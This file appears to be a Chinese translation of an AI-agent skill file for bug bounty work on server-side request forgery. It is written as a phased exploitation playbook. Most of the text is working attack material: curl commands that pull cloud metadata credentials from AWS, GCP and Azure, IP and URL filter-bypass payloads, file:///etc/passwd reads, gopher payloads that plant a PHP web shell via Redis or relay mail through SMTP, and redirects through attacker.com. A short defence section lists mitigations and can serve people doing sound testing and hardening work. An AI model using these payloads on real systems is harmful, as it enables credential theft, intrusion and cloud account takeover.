---
name: ssrf-server-side-request-forgery
title: SSRF —— 服务端请求伪造
description: 检测并利用服务端请求伪造（SSRF）漏洞，访问内部服务、云元数据端点以及受限网络资源。当测试 URL 抓取功能、Webhook 配置、文件导入、PDF 生成器或任何发起服务端 HTTP 请求的功能时，使用本技能。涵盖盲 SSRF、DNS 重绑定、云元数据利用（AWS/GCP/Azure）以及协议走私，以实现最大影响。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [ssrf, server-side-request-forgery, cloud-metadata, aws-ssrf, internal-access, dns-rebinding, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/ssrf-server-side-request-forgery/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# SSRF —— 服务端请求伪造

## 使用场景
- 在测试抓取 URL 的功能时（通过 URL 上传图片、链接预览、Webhook）
- 当 PDF/文档生成器接受外部资源时
- 在测试导入功能时（从 URL 导入 CSV、RSS 订阅源）
- 当应用程序代理请求或与外部服务集成时
- 在测试云托管应用程序的元数据端点访问时

## 前置条件
- 带有 Collaborator 或 Interactsh 的 Burp Suite，用于盲 SSRF 检测
- 了解目标云服务商（AWS/GCP/Azure），用于元数据攻击
- 用于手动测试的 `curl`
- 用于自动化利用的 SSRFMap

## 工作流程

### 阶段 1：识别 SSRF 入口点

```bash
# 常见的易受 SSRF 攻击的功能：
# - 通过 URL 上传图片/文件
# - Webhook 配置
# - PDF/HTML 渲染器（wkhtmltopdf、puppeteer）
# - 链接预览 / URL 展开
# - RSS/Atom 订阅源解析器
# - 从 URL 导入功能
# - OAuth 回调 URL
# - 服务端包含（SSI）

# 使用 Burp Collaborator / Interactsh 测试
# 将任意 URL 参数替换为你的回调服务器：
curl "https://target.com/api/fetch?url=https://YOUR-COLLAB-ID.oastify.com"
curl "https://target.com/api/preview?link=https://YOUR-COLLAB-ID.oastify.com"

# 检查盲 SSRF（不返回响应，但请求已被发出）
# 使用 interactsh 进行带外检测：
interactsh-client -v
# 使用生成的域名作为 SSRF 目标
```

### 阶段 2：内部网络访问

```bash
# 测试对内部服务的访问
# 本地回环
curl "https://target.com/fetch?url=http://127.0.0.1:80"
curl "https://target.com/fetch?url=http://localhost:8080"
curl "https://target.com/fetch?url=http://0.0.0.0:80"
curl "https://target.com/fetch?url=http://[::1]:80"

# 内部网络范围
curl "https://target.com/fetch?url=http://10.0.0.1"
curl "https://target.com/fetch?url=http://172.16.0.1"
curl "https://target.com/fetch?url=http://192.168.1.1"

# 常见内部服务
curl "https://target.com/fetch?url=http://127.0.0.1:6379"     # Redis
curl "https://target.com/fetch?url=http://127.0.0.1:9200"     # Elasticsearch
curl "https://target.com/fetch?url=http://127.0.0.1:8500"     # Consul
curl "https://target.com/fetch?url=http://127.0.0.1:2379"     # etcd
curl "https://target.com/fetch?url=http://127.0.0.1:27017"    # MongoDB
```

### 阶段 3：云元数据利用（严重影响）

```bash
# AWS IMDSv1 —— 实例元数据服务
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/"
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# 获取角色名，然后：
curl "https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME"
# 返回：AccessKeyId、SecretAccessKey、Token → 完全 AWS 访问权限

# AWS IMDSv2（需要令牌 —— 更难，但有时可绕过）
# 步骤 1：获取令牌
curl "https://target.com/fetch?url=http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" -X PUT
# 步骤 2：使用令牌访问元数据

# GCP 元数据
curl "https://target.com/fetch?url=http://metadata.google.internal/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"
curl "https://target.com/fetch?url=http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"

# Azure 元数据
curl "https://target.com/fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01" \
  -H "Metadata: true"
curl "https://target.com/fetch?url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# DigitalOcean
curl "https://target.com/fetch?url=http://169.254.169.254/metadata/v1/"
```

### 阶段 4：绕过过滤器

```bash
# IP 地址混淆
http://0x7f000001        # 127.0.0.1 的十六进制 IP
http://2130706433        # 127.0.0.1 的十进制 IP
http://017700000001      # 八进制 IP
http://127.1             # 简写形式
http://127.0.0.1.nip.io  # DNS 重绑定服务

# URL 编码
http://127.0.0.1/%2f     # URL 编码的斜杠
http://127%2e0%2e0%2e1   # URL 编码的点

# DNS 重绑定
# 使用解析到 127.0.0.1 的域名
# rebind.it、nip.io、sslip.io
http://127.0.0.1.nip.io
http://localtest.me

# 协议走私
gopher://127.0.0.1:6379/_SET%20key%20value        # 通过 gopher 访问 Redis
dict://127.0.0.1:6379/SET:key:value                # 通过 dict 访问 Redis
file:///etc/passwd                                  # 本地文件读取
ftp://127.0.0.1                                     # FTP

# 基于重定向的绕过
# 托管一个重定向：https://attacker.com/redirect → http://169.254.169.254
curl "https://target.com/fetch?url=https://attacker.com/redirect"

# URL 解析混淆
http://evil.com@127.0.0.1                          # Userinfo 绕过
http://127.0.0.1#@evil.com                         # Fragment 绕过
http://127.0.0.1%00@evil.com                       # 空字节

# 双重编码
http://%31%32%37%2e%30%2e%30%2e%31
```

### 阶段 5：基于协议的攻击

```bash
# 通过 Gopher 协议实现 Redis RCE
gopher://127.0.0.1:6379/_%2A3%0D%0A%243%0D%0ASET%0D%0A%246%0D%0Ashell%0D%0A%2430%0D%0A%0A%0A%3C%3Fphp%20system%28%24_GET%5B%22cmd%22%5D%29%3B%3F%3E%0A%0A%0D%0A

# 通过 SSRF 访问 SMTP（从内部邮件服务器发送邮件）
gopher://127.0.0.1:25/_MAIL%20FROM%3A%3Cattacker%40evil.com%3E%0ARCPT%20TO%3A%3Cvictim%40target.com%3E%0ADATA%0ASubject%3A%20SSRF%20Test%0A%0ASSRF%20Exploitation%0A.

# 使用 SSRFMap 进行自动化利用
python3 ssrfmap.py -r request.txt -p url -m readfiles
python3 ssrfmap.py -r request.txt -p url -m portscan
python3 ssrfmap.py -r request.txt -p url -m networkscan
```


## 🔵 蓝队检测
- **IMDSv2**：在所有 AWS 实例上强制启用 IMDSv2（获取令牌需要 PUT 请求）
- **网络分段**：限制应用服务器的出站连接
- **URL 验证**：将允许的域名列入白名单，阻止私有 IP 范围与元数据 IP
- **DNS 解析检查**：在服务端解析 URL，并在连接前验证 IP
- **WAF 规则**：阻断包含 `169.254.169.254`、`metadata.google.internal` 的请求

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 盲 SSRF | 服务器发出请求，但不向用户返回响应 |
| IMDS | 实例元数据服务（Instance Metadata Service）—— 可从实例内部访问的云服务商 API |
| DNS 重绑定 | 诱使 DNS 解析在初始验证之后解析到内部 IP |
| Gopher 协议 | 允许构造任意 TCP 数据流的遗留协议 |
| TOCTOU 绕过 | URL 验证中的检查时（Time-of-check）与使用时（Time-of-use）竞态条件 |

## 输出格式
```
SSRF 漏洞报告
=========================
标题：通过 Webhook URL 的 SSRF 导致 AWS 凭据窃取
严重程度：严重（CVSS 9.8）
端点：POST /api/webhooks/create
参数：callback_url

复现步骤：
1. 使用 URL 创建 Webhook：http://169.254.169.254/latest/meta-data/iam/security-credentials/
2. 触发 Webhook → 响应显示 IAM 角色名："prod-webapp-role"
3. 将 URL 设置为：http://169.254.169.254/latest/meta-data/iam/security-credentials/prod-webapp-role
4. 响应包含：AccessKeyId、SecretAccessKey、SessionToken
5. 使用凭据执行 AWS CLI：aws s3 ls → 确认拥有完整 S3 访问权限

影响：
- 通过窃取的 IAM 凭据完全接管 AWS 账户
- 访问 S3 存储桶、数据库及所有云资源
- 可能横向移动至其他 AWS 服务与账户
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- AWS：[IMDSv2 Documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- PortSwigger：[SSRF Labs](https://portswigger.net/web-security/ssrf)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/ssrf-server-side-request-forgery/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
